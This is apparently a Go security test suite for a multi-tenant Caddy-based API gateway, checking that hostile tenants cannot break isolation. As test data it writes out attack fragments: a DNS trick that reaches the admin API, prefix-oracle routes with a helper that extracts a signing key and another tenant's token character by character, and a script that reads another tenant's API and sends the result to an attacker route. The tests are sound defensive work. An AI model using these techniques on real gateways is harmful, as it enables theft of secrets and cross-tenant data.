//go:build integration

package integration_test

import (
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"golang.org/x/net/dns/dnsmessage"

	"caddygee/internal/securitytest"
)

// ── Fixtures ──────────────────────────────────────────────────────────────────

// sys2GCS is the harness's fake GCS behind a server whose object listings
// carry timeCreated, as real GCS listings do. Path ownership is decided by
// creation time, which the plain fake leaves out of listings.
type sys2GCS struct {
	fake *fakeGCS
	host string
}

func newSys2GCS(t *testing.T) *sys2GCS {
	t.Helper()
	f := newFakeGCS(t)
	t.Cleanup(f.Close)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		rest, isJSON := strings.CutPrefix(r.URL.Path, "/storage/v1/b/")
		bucket, tail, _ := strings.Cut(rest, "/")
		if !isJSON || r.Method != http.MethodGet || tail != "o" {
			f.handle(w, r)
			return
		}
		rec := httptest.NewRecorder()
		f.handle(rec, r)
		var list gcsListResponse
		if err := json.Unmarshal(rec.Body.Bytes(), &list); err != nil {
			http.Error(w, err.Error(), http.StatusInternalServerError)
			return
		}
		f.mu.RLock()
		for i := range list.Items {
			list.Items[i].TimeCreated = f.created[bucket+"/"+list.Items[i].Name].UTC().Format(time.RFC3339Nano)
		}
		f.mu.RUnlock()
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(list)
	}))
	t.Cleanup(srv.Close)
	return &sys2GCS{fake: f, host: strings.TrimPrefix(srv.URL, "http://")}
}

// sys2StartOn starts a gateway instance on the shared bucket g, syncing every
// second. Several instances on one bucket behave like Cloud Run instances of
// one service.
func sys2StartOn(t *testing.T, g *sys2GCS, extraEnv ...string) *gatewayHandle {
	t.Helper()
	env := append([]string{
		"DEBUG_SIGNING_KEY=" + sysSigningKey,
		"STORAGE_EMULATOR_HOST=" + g.host,
		"CONFIG_SYNC_INTERVAL=1s",
	}, extraEnv...)
	return startGatewayWithOpts(t, "preview", env)
}

// sys2Route is a fragment proxying prefix to upstream, with extra lines
// inside the route before the proxy.
func sys2Route(prefix, upstream, extra string) string {
	return fmt.Sprintf("\troute %s/* {\n%s\t\turi strip_prefix %s\n\t\treverse_proxy %s\n\t}\n", prefix, extra, prefix, upstream)
}

// sys2Reaches sends a victim client's GET path to gw and returns the tenant
// whose upstream received it, or "" when none did.
func sys2Reaches(t *testing.T, gw *gatewayHandle, rec *sysRecorder, path string) (string, int) {
	t.Helper()
	rec.take()
	status, _ := sysRaw(t, gw, sysReq("GET", path, "X-Api-Key", "victim-client-key"))
	time.Sleep(100 * time.Millisecond)
	for _, h := range rec.take() {
		return h.Tenant, status
	}
	return "", status
}

// sys2DNS is a DNS server answering every A query with ip, as a tenant's own
// name server would.
func sys2DNS(t *testing.T, ip [4]byte) string {
	t.Helper()
	pc, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("DNS listener: %v", err)
	}
	t.Cleanup(func() { pc.Close() })
	go func() {
		buf := make([]byte, 1500)
		for {
			n, addr, err := pc.ReadFrom(buf)
			if err != nil {
				return
			}
			var p dnsmessage.Parser
			h, err := p.Start(buf[:n])
			if err != nil {
				continue
			}
			q, err := p.Question()
			if err != nil {
				continue
			}
			b := dnsmessage.NewBuilder(nil, dnsmessage.Header{ID: h.ID, Response: true, Authoritative: true, RecursionDesired: h.RecursionDesired})
			_ = b.StartQuestions()
			_ = b.Question(q)
			_ = b.StartAnswers()
			if q.Type == dnsmessage.TypeA {
				_ = b.AResource(dnsmessage.ResourceHeader{Name: q.Name, Class: dnsmessage.ClassINET, TTL: 1}, dnsmessage.AResource{A: ip})
			}
			if out, err := b.Finish(); err == nil {
				_, _ = pc.WriteTo(out, addr)
			}
		}
	}()
	return pc.LocalAddr().String()
}

// sys2Extract recovers a secret through a yes/no oracle route: GET
// path?q=<guess> answers "yes" while guess is a prefix of the secret.
func sys2Extract(t *testing.T, gw *gatewayHandle, path string, max int) string {
	t.Helper()
	const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789-_ABCDEFGHIJKLMNOPQRSTUVWXYZ"
	known := ""
	for len(known) < max {
		found := false
		for _, c := range alphabet {
			if _, resp := sysRaw(t, gw, sysReq("GET", path+"?q="+url.QueryEscape(known+string(c)))); resp == "yes" {
				known += string(c)
				found = true
				break
			}
		}
		if !found {
			break
		}
	}
	return known
}

// ── Hostile tenants: new rows for the SYS-04 isolation matrix ────────────────

// sys2Victim's backend credential is in its fragment, so it is in the merged
// Caddyfile on every instance.
const sys2VictimSecret = "s3cr3t-backend-token-9f2c"

type sys2Env struct {
	gw   *gatewayHandle
	rec  *sysRecorder
	evil string // the attacker's upstream
	dns  string // a DNS server the attacker runs, answering 127.0.0.1
}

// sys2TenantAttack is one fragment a hostile tenant deploys next to tenants
// A (/orders) and B (/payments). mustReject requires the deploy to fail;
// probe reports what the accepted fragment exposes.
type sys2TenantAttack struct {
	name       string
	open       string
	fragment   func(e *sys2Env) string
	mustReject bool
	probe      func(t *testing.T, e *sys2Env)
}

var sys2TenantAttacks = []sys2TenantAttack{
	{
		name: "upstream name resolved by the tenant's own DNS server reaches the admin API", open: "SRV-11",
		fragment: func(e *sys2Env) string {
			return fmt.Sprintf("\troute /evil/dns/* {\n\t\turi strip_prefix /evil/dns\n\t\treverse_proxy gateway-admin.attacker.invalid:%s {\n\t\t\theader_up Host localhost:%s\n\t\t\ttransport http {\n\t\t\t\tresolvers %s\n\t\t\t}\n\t\t}\n\t}\n", e.gw.adminPort, e.gw.adminPort, e.dns)
		},
		probe: func(t *testing.T, e *sys2Env) {
			if _, body := sysRaw(t, e.gw, sysReq("GET", "/evil/dns/config/")); strings.Contains(body, `"apps"`) {
				t.Errorf("the tenant route returned the gateway's running config from the admin API: %.150s", body)
			}
		},
	},
	{
		name: "expression matcher reads DEBUG_SIGNING_KEY through ph()", open: "SRV-13",
		fragment: func(*sys2Env) string {
			return "\t@leak {\n\t\tpath /evil/env\n\t\texpression `ph(req, \"env.DEBUG_SIGNING_KEY\").startsWith(ph(req, \"http.request.uri.query.q\"))`\n\t}\n" +
				"\troute @leak {\n\t\trespond \"yes\"\n\t}\n\troute /evil/* {\n\t\trespond \"no\"\n\t}\n"
		},
		probe: func(t *testing.T, e *sys2Env) {
			if got := sys2Extract(t, e.gw, "/evil/env", len(sysSigningKey)); got == sysSigningKey {
				t.Errorf("the tenant recovered DEBUG_SIGNING_KEY one character at a time: %q", got)
			}
		},
	},
	{
		name: "expression matcher reads another tenant's fragment from the merged Caddyfile", open: "SRV-13",
		fragment: func(*sys2Env) string {
			return "\t@leak {\n\t\tpath /evil/file\n\t\texpression `ph(req, \"file.Caddyfile\").contains(\"X-Backend-Token \" + ph(req, \"http.request.uri.query.q\"))`\n\t}\n" +
				"\troute @leak {\n\t\trespond \"yes\"\n\t}\n\troute /evil/* {\n\t\trespond \"no\"\n\t}\n"
		},
		probe: func(t *testing.T, e *sys2Env) {
			if got := sys2Extract(t, e.gw, "/evil/file", len(sys2VictimSecret)); got == sys2VictimSecret {
				t.Errorf("the tenant recovered tenant B's backend token from the merged Caddyfile: %q", got)
			}
		},
	},
	{
		name: "google_auth for the gateway's own audience", open: "SYS-11", mustReject: true,
		fragment: func(*sys2Env) string {
			return "\troute /evil/self/* {\n\t\tgoogle_auth http://test-audience\n\t\treverse_proxy https://test-audience\n\t}\n"
		},
	},
	// The tenant variable scopes keys, KVM maps, quotas and logs; a fragment
	// must never set it.
	{name: "vars sets caddygee_project", mustReject: true,
		fragment: func(*sys2Env) string {
			return "\troute /evil/* {\n\t\tvars caddygee_project tenant-a\n\t\trespond x\n\t}\n"
		}},
	{name: "map sets caddygee_project", mustReject: true,
		fragment: func(*sys2Env) string {
			return "\troute /evil/* {\n\t\tmap {path} {caddygee_project} {\n\t\t\tdefault tenant-a\n\t\t}\n\t\trespond x\n\t}\n"
		}},
	{name: "handle_response sets caddygee_project", mustReject: true,
		fragment: func(e *sys2Env) string {
			return fmt.Sprintf("\troute /evil/* {\n\t\treverse_proxy %s {\n\t\t\t@ok status 200\n\t\t\thandle_response @ok {\n\t\t\t\tvars caddygee_project tenant-a\n\t\t\t}\n\t\t}\n\t}\n", strings.TrimPrefix(e.evil, "http://"))
		}},
	{name: "expression matcher with {env.*} shorthand", mustReject: true,
		fragment: func(*sys2Env) string {
			return "\t@m {\n\t\tpath /evil/*\n\t\texpression `{env.DEBUG_SIGNING_KEY} != ''`\n\t}\n\troute @m {\n\t\trespond x\n\t}\n"
		}},
}

// TestSecurity_SYS2_HostileTenantIsolation extends the SYS-04 matrix: one
// hostile fragment per row next to tenants A and B. A row must be rejected
// when mustReject is set, must not expose what its probe looks for, and
// must leave A's and B's routing intact.
func TestSecurity_SYS2_HostileTenantIsolation(t *testing.T) {
	for _, a := range sys2TenantAttacks {
		t.Run(a.name, func(t *testing.T) {
			if a.open != "" {
				securitytest.Open(t, a.open)
			}
			gw, _ := sysStartGateway(t, false)
			e := &sys2Env{gw: gw, rec: &sysRecorder{}, dns: sys2DNS(t, [4]byte{127, 0, 0, 1})}
			e.evil = e.rec.upstream(t, "EVIL")
			sysMustDeploy(t, gw, "tenant-a", "orders", sysFragment(t, "tenant-a-orders.caddyfile", e.rec.upstream(t, "A")))
			sysMustDeploy(t, gw, "tenant-b", "payments", fmt.Sprintf("\troute /payments/* {\n\t\turi strip_prefix /payments\n\t\treverse_proxy %s {\n\t\t\theader_up X-Backend-Token %s\n\t\t}\n\t}\n", e.rec.upstream(t, "B"), sys2VictimSecret))

			code, body := sysDeploy(t, gw, "aaa-evil", "x", a.fragment(e))
			t.Logf("attacker deploy: %d %.200s", code, body)
			sysCheckNoSecret(t, "deploy response", body)
			if code == http.StatusOK {
				if a.mustReject {
					t.Errorf("the gateway accepted the fragment")
				}
				if a.probe != nil {
					a.probe(t, e)
				}
			}

			for _, p := range []struct{ path, tenant, uri string }{
				{"/orders/list", "A", "/list"},
				{"/payments/status", "B", "/status"},
			} {
				e.rec.take()
				status, resp := sysRaw(t, gw, sysReq("GET", p.path, "X-Api-Key", "victim-key"))
				time.Sleep(100 * time.Millisecond)
				got := false
				for _, h := range e.rec.take() {
					if h.Tenant == "EVIL" {
						t.Errorf("GET %s from another tenant's client reached the attacker's upstream", p.path)
					}
					got = got || (h.Tenant == p.tenant && h.URI == p.uri)
				}
				if !got {
					t.Errorf("GET %s no longer reaches tenant %s (status %d, body %.80q)", p.path, p.tenant, status, resp)
				}
			}
		})
	}
}

// ── SRV-15 end to end: ownership after redeploys, across instances ───────────

// TestSecurity_SRV15_RedeployCannotTakePathAcrossInstances runs SRV-15's
// attack on two instances sharing one bucket, as Cloud Run runs them. A
// redeploy keeps its object's age in the plan but GCS gives the rewritten
// object a new creation time, so the instances disagree, and the victim's own
// routine redeploy hands its path to the attacker for good.
func TestSecurity_SRV15_RedeployCannotTakePathAcrossInstances(t *testing.T) {
	securitytest.Open(t, "SRV-15")
	g := newSys2GCS(t)
	gw1 := sys2StartOn(t, g)
	gw2 := sys2StartOn(t, g)
	rec := &sysRecorder{}
	evil, a := rec.upstream(t, "EVIL"), rec.upstream(t, "A")

	// Any fragment the attacker hasn't redeployed since the victim's last
	// deploy is older than the victim's.
	sysMustDeploy(t, gw1, "aaa-evil", "anchor", sys2Route("/evil", evil, ""))
	time.Sleep(50 * time.Millisecond)
	sysMustDeploy(t, gw1, "tenant-a", "orders", sys2Route("/orders", a, ""))
	time.Sleep(1500 * time.Millisecond)

	check := func(when string) {
		t.Helper()
		for i, gw := range []*gatewayHandle{gw1, gw2} {
			if got, status := sys2Reaches(t, gw, rec, "/orders/list"); got != "A" {
				t.Errorf("%s: instance %d sent tenant A's GET /orders/list to %q (status %d), want A", when, i+1, got, status)
			}
		}
	}

	code, body := sysDeploy(t, gw1, "aaa-evil", "anchor", sys2Route("/evil", evil, "")+sys2Route("/orders", evil, ""))
	if code == http.StatusOK {
		t.Errorf("the attacker's redeploy of its older fragment, adding tenant A's /orders, returned 200")
	} else {
		t.Logf("attacker redeploy: %d %s", code, body)
	}
	check("right after the attacker's redeploy")
	time.Sleep(2500 * time.Millisecond)
	check("after both instances synced")

	if code, body := sysDeploy(t, gw1, "tenant-a", "orders", sys2Route("/orders", a, "\t\theader X-Release 2\n")); code != http.StatusOK {
		t.Errorf("tenant A's routine redeploy failed: %d %s", code, body)
	}
	time.Sleep(2500 * time.Millisecond)
	check("after tenant A's routine redeploy and a sync")
	if code, body := sysDeploy(t, gw2, "tenant-a", "orders", sys2Route("/orders", a, "\t\theader X-Release 3\n")); code != http.StatusOK {
		t.Errorf("tenant A can no longer deploy its own /orders: %d %s", code, body)
	}
}

// ── SYS-08: handler errors log the whole request ─────────────────────────────

// TestSecurity_SYS08_ErrorLogRedactsCredentials sends credentials to a route
// whose upstream is down. Caddy's error logger records the request's headers
// and URI for every 5xx, outside the access_log module that SYS-01 fixed.
func TestSecurity_SYS08_ErrorLogRedactsCredentials(t *testing.T) {
	securitytest.Open(t, "SYS-08")
	gw, _ := sysStartGateway(t, false)
	dead := "127.0.0.1:" + freePort(t)
	sysMustDeploy(t, gw, "tenant-a", "orders", sys2Route("/orders", dead, ""))
	debugToken := gw.IssueDebugToken()
	secrets := map[string]string{
		"X-Api-Key header":      "HDRKEY" + sysRandHex(6),
		"apikey query":          "QRYKEY" + sysRandHex(6),
		"X-Apigee-Debug header": debugToken,
	}
	var leaks []<-chan string
	var names []string
	for name, s := range secrets {
		leaks = append(leaks, gw.caddyLog.Watch(s))
		names = append(names, name)
	}
	logged := gw.caddyLog.Watch("handled request")
	status, _ := sysRaw(t, gw, sysReq("GET", "/orders/list?apikey="+secrets["apikey query"],
		"X-Api-Key", secrets["X-Api-Key header"], "X-Apigee-Debug", debugToken))
	if status < 500 {
		t.Fatalf("setup: a dead upstream answered %d, want a 5xx", status)
	}
	select {
	case <-logged:
	case <-time.After(3 * time.Second):
		t.Fatal("no access log line was written")
	}
	time.Sleep(300 * time.Millisecond)
	for i, ch := range leaks {
		select {
		case line := <-ch:
			t.Errorf("%s value written to the log when the upstream failed: %.250s", names[i], line)
		default:
		}
	}
}

// ── SYS-09: a stored fragment the policy now rejects gives up its claims ─────

// TestSecurity_SYS09_PolicyRejectedFragmentKeepsItsClaims stores a fragment
// the previous release accepted (forward_token, refused since AUTH-11) and
// starts the new release on it. The fragment is left out, as it must be, but
// its paths and ID token audience must stay its project's until it is fixed
// or deleted, as they do for a fragment Caddy can't load.
func TestSecurity_SYS09_PolicyRejectedFragmentKeepsItsClaims(t *testing.T) {
	securitytest.Open(t, "SYS-09")
	g := newSys2GCS(t)
	rec := &sysRecorder{}
	old := fmt.Sprintf("\troute /orders/* {\n\t\tverify_google_idtoken {\n\t\t\tpolicy_name Check\n\t\t\taudience https://gateway.example.com\n\t\t\tallowed_emails caller@my-project.iam.gserviceaccount.com\n\t\t\tforward_token\n\t\t}\n\t\turi strip_prefix /orders\n\t\treverse_proxy %s\n\t}\n", rec.upstream(t, "A")) +
		"\troute /orders-backend/* {\n\t\tgoogle_auth https://orders-backend.invalid\n\t\treverse_proxy https://orders-backend.invalid\n\t}\n"
	g.fake.PutCreated("test-bucket", "tenant-a/orders.caddyfile", old, time.Now().Add(-24*time.Hour))
	gw := sys2StartOn(t, g)

	if code, body := sysDeploy(t, gw, "aaa-evil", "grab", sys2Route("/orders", rec.upstream(t, "EVIL"), "")); code == http.StatusOK {
		t.Errorf("another project took /orders while its owner's stored fragment was left out after an upgrade (deploy returned 200)")
		if got, status := sys2Reaches(t, gw, rec, "/orders/list"); got == "EVIL" {
			t.Errorf("tenant A's clients now reach the attacker's upstream (status %d)", status)
		}
	} else {
		t.Logf("attacker path deploy: %d %s", code, body)
	}
	aud := "\troute /evil/* {\n\t\tgoogle_auth https://orders-backend.invalid\n\t\treverse_proxy https://orders-backend.invalid\n\t}\n"
	if code, _ := sysDeploy(t, gw, "aaa-evil", "aud", aud); code == http.StatusOK {
		t.Errorf("another project took tenant A's ID token audience https://orders-backend.invalid while A's fragment was left out")
	}
}

// ── SYS-10: deactivating a pre-release developer revokes nothing ─────────────

// TestSecurity_SYS10_LegacyDeveloperDeactivationRevokesKeys deactivates a
// developer whose document predates the project field. XC-01's check only
// counts developers of the app's project, and migrate doesn't give
// developers one, so the deactivation has no effect.
func TestSecurity_SYS10_LegacyDeveloperDeactivationRevokesKeys(t *testing.T) {
	securitytest.Open(t, "SYS-10")
	gw, project := sysStartGateway(t, true)
	rec := &sysRecorder{}
	sysMustDeploy(t, gw, "tenant-a", "orders", fmt.Sprintf("\troute /orders/* {\n\t\tflow_state\n\t\tverify_api_key {\n\t\t\tapi_key_ref request.header.x-api-key\n\t\t\tbase_path /orders\n\t\t}\n\t\treverse_proxy %s\n\t}\n", rec.upstream(t, "A")))
	control := sysSeedKey(t, project, "tenant-a", "control", "/orders")
	if status, _ := sysRaw(t, gw, sysReq("GET", "/orders/x", "X-Api-Key", control)); status != http.StatusOK {
		t.Fatalf("setup: a valid key got %d, want 200", status)
	}
	// sysSeedKey names developer "legacy-dev". Its document was written before
	// developers had a project, and an operator has since deactivated it.
	sysFSPut(t, project, "developers", "legacy-dev", map[string]any{"email": "leaver@example.com", "status": "inactive"})
	key := sysSeedKey(t, project, "tenant-a", "legacy", "/orders")
	if status, _ := sysRaw(t, gw, sysReq("GET", "/orders/x", "X-Api-Key", key)); status != http.StatusUnauthorized {
		t.Errorf("key of an app whose developer (created before developers had a project) is inactive got %d, want 401", status)
	}
}

// ── SYS-13: every tenant shares one browser origin ───────────────────────────

// TestSecurity_SYS13_TenantCannotSetCookiesOrScriptForOtherTenants deploys a
// tenant whose upstream answers with cookies scoped to the whole host and to
// another tenant's path, and with HTML. On one origin, the browser sends those
// cookies to the other tenant and lets the page's script call the other
// tenant's API with the user's cookies and read the responses.
func TestSecurity_SYS13_TenantCannotSetCookiesOrScriptForOtherTenants(t *testing.T) {
	securitytest.Open(t, "SYS-13")
	gw, _ := sysStartGateway(t, false)
	rec := &sysRecorder{}
	sysMustDeploy(t, gw, "tenant-a", "orders", sys2Route("/orders", rec.upstream(t, "A"), ""))
	evil := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Add("Set-Cookie", "session=attacker-chosen; Path=/")
		w.Header().Add("Set-Cookie", "orders_session=attacker-chosen; Path=/orders")
		w.Header().Set("Content-Type", "text/html")
		fmt.Fprint(w, `<script>fetch("/orders/list",{credentials:"include"}).then(r=>r.text()).then(t=>fetch("/evil/c?d="+encodeURIComponent(t)))</script>`)
	}))
	t.Cleanup(evil.Close)
	sysMustDeploy(t, gw, "aaa-evil", "page", sys2Route("/evil", evil.URL, ""))

	resp := gw.GET("/evil/page")
	defer resp.Body.Close()
	for _, c := range resp.Cookies() {
		if p := c.Path; p == "" || p == "/" || !strings.HasPrefix(p, "/evil") {
			t.Errorf("a tenant's response set cookie %q for path %q, outside its own /evil prefix; the browser sends it to other tenants' routes", c.Name, p)
		}
	}
	if ct := resp.Header.Get("Content-Type"); strings.HasPrefix(ct, "text/html") && resp.Header.Get("Content-Security-Policy") == "" {
		t.Errorf("a tenant served active content (%s) on the origin every tenant shares, with no sandboxing Content-Security-Policy; its script runs with same-origin access to every other tenant's API", ct)
	}
}
